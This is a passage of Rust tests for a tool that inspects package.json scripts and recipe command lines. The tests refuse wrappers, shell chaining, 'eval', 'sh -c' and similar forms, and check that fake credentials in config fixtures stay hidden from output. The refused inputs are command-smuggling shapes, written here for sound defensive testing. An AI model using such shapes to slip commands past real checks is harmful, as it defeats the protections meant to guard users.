            assert!(run.links.iter().any(|l| l.starts_with(&format!("{linked} is a link to "))), "{line}: {:?}", run.links);
            assert!(!run.resolved() && risky_scripts(&run).is_some() && confirmation_for(ws.path(), &recipe).is_none(), "{line}");
        }
        // Settings that can hold credentials are bound by digest only.
        let ws = tree(&[("Gemfile", "gem \"rails\"\n"), (".bundle/config", "BUNDLE_GEMS__EXAMPLE__COM: \"user:s3cret\"\n"), ("NuGet.config", "<add key=\"ClearTextPassword\" value=\"s3cret\" />")]);
        let recipe = Recipe::new(RecipeKind::Tests, "x", ".").command("bundle install");
        assert!(!format!("{:?}", execution_lines(ws.path(), &recipe)).contains("s3cret"));
    }

    #[test]
    fn the_words_a_call_hands_a_script_are_judged_with_its_body() {
        let mut recipe = Recipe::new(RecipeKind::Tests, "x", ".").command("npm run check -- --dir tools");
        // Handed to a tool, they are its arguments.
        let pkg = r#"{"scripts":{"check":"vitest run","inner":"pnpm test","test":"vitest run"},"devDependencies":{"vitest":"3"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        assert!(recipe_run(ws.path(), &recipe).resolved());
        // Handed to a body that ends in a package manager's call, they would
        // be that call's own flags: the body isn't followed as it runs.
        recipe.command = Some("npm run inner -- --dir tools".to_string());
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.unfollowed.contains(&("inner".to_string(), PM_FLAG)) && !run.resolved() && run.every, "{run:?}");
        for line in ["pnpm run inner -C tools", "yarn run inner --cwd tools", "npm run inner -- --prefix tools"] {
            recipe.command = Some(line.to_string());
            assert!(recipe_run(ws.path(), &recipe).unfollowed.contains(&("inner".to_string(), PM_FLAG)), "{line}");
        }
        // The same script reached plainly is followed.
        recipe.command = Some("npm run inner".to_string());
        assert!(recipe_run(ws.path(), &recipe).resolved());
        // A word that would name another script is followed to that script.
        let pkg = r#"{"scripts":{"a":"yarn","hidden":"node tools/x.js"}}"#;
        let ws = tree(&[("package.json", pkg)]);
        recipe.command = Some("npm run a -- run hidden".to_string());
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.scripts.iter().any(|(n, _)| n == "hidden") && run.files == ["tools/x.js"], "{run:?}");
        // pnpm and yarn: a `--` after the script isn't followed.
        assert_eq!(unfollowable("pnpm run dev -- --port 1"), Some(PM_SEPARATOR));
        assert_eq!(unfollowable("yarn run dev --cwd web -- x"), Some(PM_SEPARATOR));
    }

    #[test]
    fn one_parser_judges_every_body_so_nothing_hides_a_package_manager_call() {
        let mut recipe = Recipe::new(RecipeKind::WebDev, "x", ".").command("npm run dev");
        recipe.port = Some(WORKSPACE_PORT);
        // A wrapper, a quote or a newline in front of `npm start`: npm would
        // run server.js, and the dev script fails closed instead.
        for dev in ["time npm start", "\"npm\" start", "vite\nnpm start"] {
            let pkg = serde_json::json!({ "scripts": { "dev": dev }, "devDependencies": { "vite": "6" } }).to_string();
            let ws = tree(&[("package.json", pkg.as_str()), ("server.js", ""), ("node_modules/.keep", "")]);
            assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev), "{dev:?}");
            let run = recipe_run(ws.path(), &recipe);
            assert!(run.unfollowed.iter().any(|(n, _)| n == "dev"), "{dev:?}: {run:?}");
            assert!(!run.resolved() && run.every && run.runs_project_code(), "{dev:?}");
        }
        assert_eq!(unfollowable("time npm start"), Some(NOT_FOLLOWED));
        assert_eq!(unfollowable("\"npm\" start"), Some(SHELL_CHARS));
        assert_eq!(unfollowable("vite\nnpm start"), Some(SHELL_CHARS));
        // `time npm ci` installs: the postinstall it runs is listed, checked and hashed.
        let pkg = r#"{"scripts":{"predev":"time npm ci","dev":"vite","postinstall":"node tools/x.js"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.unfollowed.contains(&("predev".to_string(), NOT_FOLLOWED)), "{run:?}");
        assert!(run.scripts.iter().any(|(n, _)| n == "postinstall") && run.files.contains(&"tools/x.js".to_string()), "{run:?}");
        assert!(execution_lines(ws.path(), &recipe).contains(&"package.json \"postinstall\": node tools/x.js".to_string()));
        // Parentheses: `(npm pack)` runs `prepack`, which is listed, checked and hashed.
        let pkg = r#"{"scripts":{"predev":"(npm pack)","dev":"vite","prepack":"node tools/x.js"},"devDependencies":{"vite":"6"}}"#;
        let ws = tree(&[("package.json", pkg), ("node_modules/.keep", "")]);
        assert!(infer(ws.path()).iter().all(|r| r.kind != RecipeKind::WebDev));
        let run = recipe_run(ws.path(), &recipe);
        assert!(run.unfollowed.contains(&("predev".to_string(), SHELL_CHARS)), "{run:?}");
        assert!(run.scripts.iter().any(|(n, b)| n == "prepack" && b == "node tools/x.js") && run.files.contains(&"tools/x.js".to_string()));
        assert!(execution_lines(ws.path(), &recipe).contains(&"package.json \"prepack\": node tools/x.js".to_string()));
        for body in ["(bun x)", "(cd web)", "(node x.js)", "{ npm pack; }", "vite > out.log", "vite < in", "vite | cat", "vite; npm pack", "vite & npm pack", "! vite", "vite #x", "vite ~/x", "vite\r\nnpm pack", "vite &&", "&& vite"] {
            assert_eq!(unfollowable(body), Some(SHELL_CHARS), "{body:?}");
        }
        // A wrapper or an environment prefix in any part, not just the first.
        for (body, why) in [
            ("vite && time npm start", NOT_FOLLOWED),
            ("tsc -b && nice npm run gen", NOT_FOLLOWED),
            ("tsc -b && exec vite", NOT_FOLLOWED),
            ("vite && concurrently npm:gen", NOT_FOLLOWED),
            ("my-runner npm run gen", NOT_FOLLOWED),
            ("tsc -b && X=1 npm run gen", NOT_FOLLOWED),
            ("tsc -b && env npm run gen", NOT_FOLLOWED),
        ] {
            assert_eq!(unfollowable(body), Some(why), "{body}");
        }
        // What the parser accepts is exactly what is followed.
        let scope = sample_scope();
        let accepted = parse_command("npm ci && npm run gen -- --x && yarn test", &scope).unwrap();
        assert_eq!((accepted.calls, accepted.install), (vec![call("gen", &["--x"]), call("test", &[])], true));
        assert_eq!(parse_command("vite --port 1", &scope), Ok(Parsed { tools: vec!["vite".to_string()], ..Parsed::default() }));
        assert_eq!(parse_command("go run . --help", &scope), Ok(Parsed { fixed: true, ..Parsed::default() }));
        assert_eq!(parse_command("npm run watch", &scope), Ok(Parsed { calls: vec![call("watch", &[])], ..Parsed::default() }));
    }

    #[test]
    fn a_line_and_a_body_get_the_same_verdict() {
        let followed: &[&str] = &[
            // Real-world shapes that must keep working.
            "vite",
            "vite --port 1",
            "next dev",
            "vitest run",
            "node server.js",
            "node tools/x.js --flag",
            "tsc -b && npm test",
            "npm run gen",
            "pnpm run gen",
            "yarn run gen",
            "npm test",
            "yarn start",
            "npm run gen -- --x",
            "pnpm run serve --port 1",
            "npm ci && npm run gen",
            // A toolchain's fixed line, in a script as on the recipe's line.
            "mvn test",
            "dotnet test",
            "bundle install",
        ];
        let refused: &[(&str, &str)] = &[
            // A package manager's own flags after test, start or the script.
            ("pnpm test --dir tools", PM_FLAG),
            ("pnpm test -C tools", PM_FLAG),
            ("pnpm test --prefix tools", PM_FLAG),
            ("pnpm start --dir tools", PM_FLAG),
            ("yarn test --cwd tools", PM_FLAG),
            ("npm test --prefix tools", PM_FLAG),
            ("npm run gen --prefix tools", PM_FLAG),
            ("npm --prefix web run gen", PM_FLAG),
            ("pnpm -C web run gen", PM_FLAG),
            ("yarn --cwd web run gen", PM_FLAG),
            ("pnpm run gen -- -C tools", PM_SEPARATOR),
            ("yarn run gen --cwd tools -- x", PM_SEPARATOR),
            // Another spelling or version of a package manager.
            ("corepack npm@10.9.2 start", SHELL_CHARS),
            ("corepack yarn@1.22.22 --cwd sub run gen", SHELL_CHARS),
            ("corepack npm start", NOT_FOLLOWED),
            ("yarnpkg --cwd sub run gen", NOT_FOLLOWED),
            ("yarnpkg run gen", NOT_FOLLOWED),
            ("npx vite", NOT_FOLLOWED),
            ("pnpx vite", NOT_FOLLOWED),
            ("node_modules/.bin/vite", NOT_FOLLOWED),
            // A wrapper, a runner, an environment prefix, a shell.
            ("time npm start", NOT_FOLLOWED),
            ("time npm ci", NOT_FOLLOWED),
            ("nice npm run gen", NOT_FOLLOWED),
            ("env npm run gen", NOT_FOLLOWED),
            ("X=1 npm run gen", NOT_FOLLOWED),
            ("exec vite", NOT_FOLLOWED),
            ("concurrently npm:gen", NOT_FOLLOWED),
            ("run-s gen", NOT_FOLLOWED),
            ("vite && time npm start", NOT_FOLLOWED),
            ("cd web && npm run gen", NOT_FOLLOWED),
            ("sh -c vite", NOT_FOLLOWED),
            ("eval vite", NOT_FOLLOWED),
            (". ./env.sh", NOT_FOLLOWED),
            ("some-unknown-program --serve", NOT_FOLLOWED),
            ("bun run gen", BUN_WHY),
            // Quotes, newlines, parentheses and other shell characters.
            ("\"npm\" start", SHELL_CHARS),
            ("vite\nnpm start", SHELL_CHARS),
            ("(npm pack)", SHELL_CHARS),
            ("(bun x)", SHELL_CHARS),
            ("(cd web)", SHELL_CHARS),
            ("(node x.js)", SHELL_CHARS),
            ("npm run gen | cat", SHELL_CHARS),
            ("npm run gen; npm pack", SHELL_CHARS),
            ("vite & npm pack", SHELL_CHARS),
            ("vite > out.log", SHELL_CHARS),
            ("! vite", SHELL_CHARS),
            ("vite #x", SHELL_CHARS),
            ("vite &&", SHELL_CHARS),
            ("vite $X", "a shell expansion ($)"),
            ("npm run se''rve", "a quote inside a word"),
            // Package-manager commands outside the forms, install hooks included.
            ("npm pack", PM_OTHER),
            ("npm it", PM_OTHER),
            ("npm isntall", PM_OTHER),
            ("npm version patch", PM_OTHER),
            ("npm rebuild", PM_OTHER),
            ("pnpm pack", PM_OTHER),
            ("npm restart", PM_OTHER),
            ("yarn gen", PM_OTHER),
            ("npm exec vite", PM_OTHER),
            ("npm run missing", UNDECLARED),
            // An interpreter on anything but one project file.
            ("node -e 1", FILE_FORM),
            ("node .", FILE_FORM),
            ("node --require ./x.js server.js", FILE_FORM),
            ("node ../x.js", FILE_FORM),
            // A tool that isn't declared, or pointed outside the folder.
            ("eslint .", NOT_FOLLOWED),
            ("vite --config ../vite.config.js", TOOL_FORM),
            // A toolchain's fixed line with anything changed.
            ("./mvnw -q test", NOT_FOLLOWED),
            ("./gradlew test", NOT_FOLLOWED),
            ("docker compose up -d", NOT_FOLLOWED),
            ("dotnet run", NOT_FOLLOWED),
        ];
        let rows = followed.iter().map(|s| (*s, None)).chain(refused.iter().map(|(s, why)| (*s, Some(*why))));
        for (s, verdict) in rows {
            let pkg = serde_json::json!({
                "scripts": { "dev": s, "gen": "tsc -b", "test": "vitest run", "start": "vite", "serve": "vite" },
                "devDependencies": { "vite": "6", "vitest": "3", "typescript": "5", "next": "16" }
            });
            let text = pkg.to_string();
            let ws = tree(&[("package.json", text.as_str())]);
            // The parser's own verdict.
            assert_eq!(parse_command(s, &Scope::of(Some(&pkg))).err(), verdict, "{s:?}");
            // As the recipe's own line.
            let line = recipe_run(ws.path(), &Recipe::new(RecipeKind::Cli, "x", ".").command(s));
            let as_line = line.unfollowed.iter().find(|(n, _)| n.is_empty()).map(|(_, why)| *why);
            assert_eq!(as_line, verdict, "as a line: {s:?}");
            // As a script body the line reaches.
            let body = recipe_run(ws.path(), &Recipe::new(RecipeKind::Cli, "x", ".").command("npm run dev"));
            let as_body = body.unfollowed.iter().find(|(n, _)| n == "dev").map(|(_, why)| *why);
            assert_eq!(as_body, verdict, "as a body: {s:?}");
            // Followed means resolved; refused means never kept or offered
            // on its own, with every script listed and checked.
            assert_eq!(line.resolved(), verdict.is_none(), "as a line: {s:?}");
            assert_eq!(body.resolved(), verdict.is_none(), "as a body: {s:?}");
            assert_eq!(body.every, verdict.is_some(), "as a body: {s:?}");
        }
    }
}
